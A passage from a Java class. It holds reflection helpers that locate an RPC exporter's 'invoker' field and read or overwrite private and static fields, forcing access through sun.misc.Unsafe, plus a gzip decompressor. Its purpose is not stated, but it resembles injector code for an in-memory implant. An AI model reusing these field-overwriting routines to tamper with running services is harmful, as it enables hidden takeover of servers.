        Object holder = exporter;
        Set<Object> seen = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        while (holder != null && seen.add(holder)) {
            Field invokerField = findField(holder.getClass(), "invoker");
            if (invokerField != null) {
                try {
                    Object invoker = readField(holder, invokerField);
                    if (invoker == null) {
                        return null;
                    }
                    Object url = invokeOptionalCompatible(invoker, "getUrl");
                    if (url == null) {
                        url = invokeOptionalCompatible(exporter, "getUrl");
                    }
                    return new Object[]{protocol, holder, invokerField, invoker, url};
                } catch (Throwable ignored) {
                    return null;
                }
            }
            holder = getFieldValue(holder, "exporter");
        }
        return null;
    }

    private static Field findField(Class<?> type, String name) {
        Class<?> current = type;
        while (current != null && current != Object.class) {
            try {
                return current.getDeclaredField(name);
            } catch (NoSuchFieldException ignored) {
                current = current.getSuperclass();
            }
        }
        return null;
    }

    private static Method findMethod(Class<?> type, String name) {
        try {
            return type.getMethod(name, new Class[0]);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static Object getFieldValue(Object target, String name) {
        if (target == null) {
            return null;
        }
        Field field = findField(target.getClass(), name);
        if (field == null) {
            return null;
        }
        try {
            return readField(target, field);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static Object readField(Object target, Field field) throws Exception {
        try {
            field.setAccessible(true);
            return field.get(target);
        } catch (Throwable error) {
            return readWithUnsafe(target, field);
        }
    }

    private static Object readWithUnsafe(Object target, Field field) throws Exception {
        return accessFieldWithUnsafe(target, field, null, false);
    }

    private static void writeField(Object target, Field field, Object value) throws Exception {
        try {
            field.setAccessible(true);
            field.set(target, value);
            return;
        } catch (Throwable ignored) {
        }
        accessFieldWithUnsafe(target, field, value, true);
    }

    private static Object accessFieldWithUnsafe(Object target, Field field, Object value, boolean write)
            throws Exception {
        Class<?> unsafeType = Class.forName("sun.misc.Unsafe");
        Field theUnsafe = unsafeType.getDeclaredField("theUnsafe");
        theUnsafe.setAccessible(true);
        Object unsafe = theUnsafe.get(null);
        boolean isStatic = Modifier.isStatic(field.getModifiers());
        Object base;
        long offset;
        if (isStatic) {
            base = unsafeType.getMethod("staticFieldBase", new Class[]{Field.class})
                    .invoke(unsafe, new Object[]{field});
            offset = ((Long) unsafeType.getMethod("staticFieldOffset", new Class[]{Field.class})
                    .invoke(unsafe, new Object[]{field})).longValue();
        } else {
            base = target;
            offset = ((Long) unsafeType.getMethod("objectFieldOffset", new Class[]{Field.class})
                    .invoke(unsafe, new Object[]{field})).longValue();
        }
        if (write) {
            unsafeType.getMethod("putObject", new Class[]{Object.class, Long.TYPE, Object.class})
                    .invoke(unsafe, new Object[]{base, Long.valueOf(offset), value});
            return null;
        }
        return unsafeType.getMethod("getObject", new Class[]{Object.class, Long.TYPE})
                .invoke(unsafe, new Object[]{base, Long.valueOf(offset)});
    }

    private static Object invokeOptional(Object target, String name) {
        if (target == null) {
            return null;
        }
        try {
            return target.getClass().getMethod(name, new Class[0]).invoke(target, new Object[0]);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static String stringValue(Object value) {
        return value == null ? "" : String.valueOf(value);
    }

    private static byte[] gzipDecompress(byte[] data) throws IOException {
        ByteArrayOutputStream output = new ByteArrayOutputStream();
        GZIPInputStream input = new GZIPInputStream(new ByteArrayInputStream(data));
        try {
            byte[] buffer = new byte[4096];
            int count;
            while ((count = input.read(buffer)) >= 0) {
                output.write(buffer, 0, count);
            }
        } finally {
            input.close();
        }
        return output.toByteArray();
    }
}
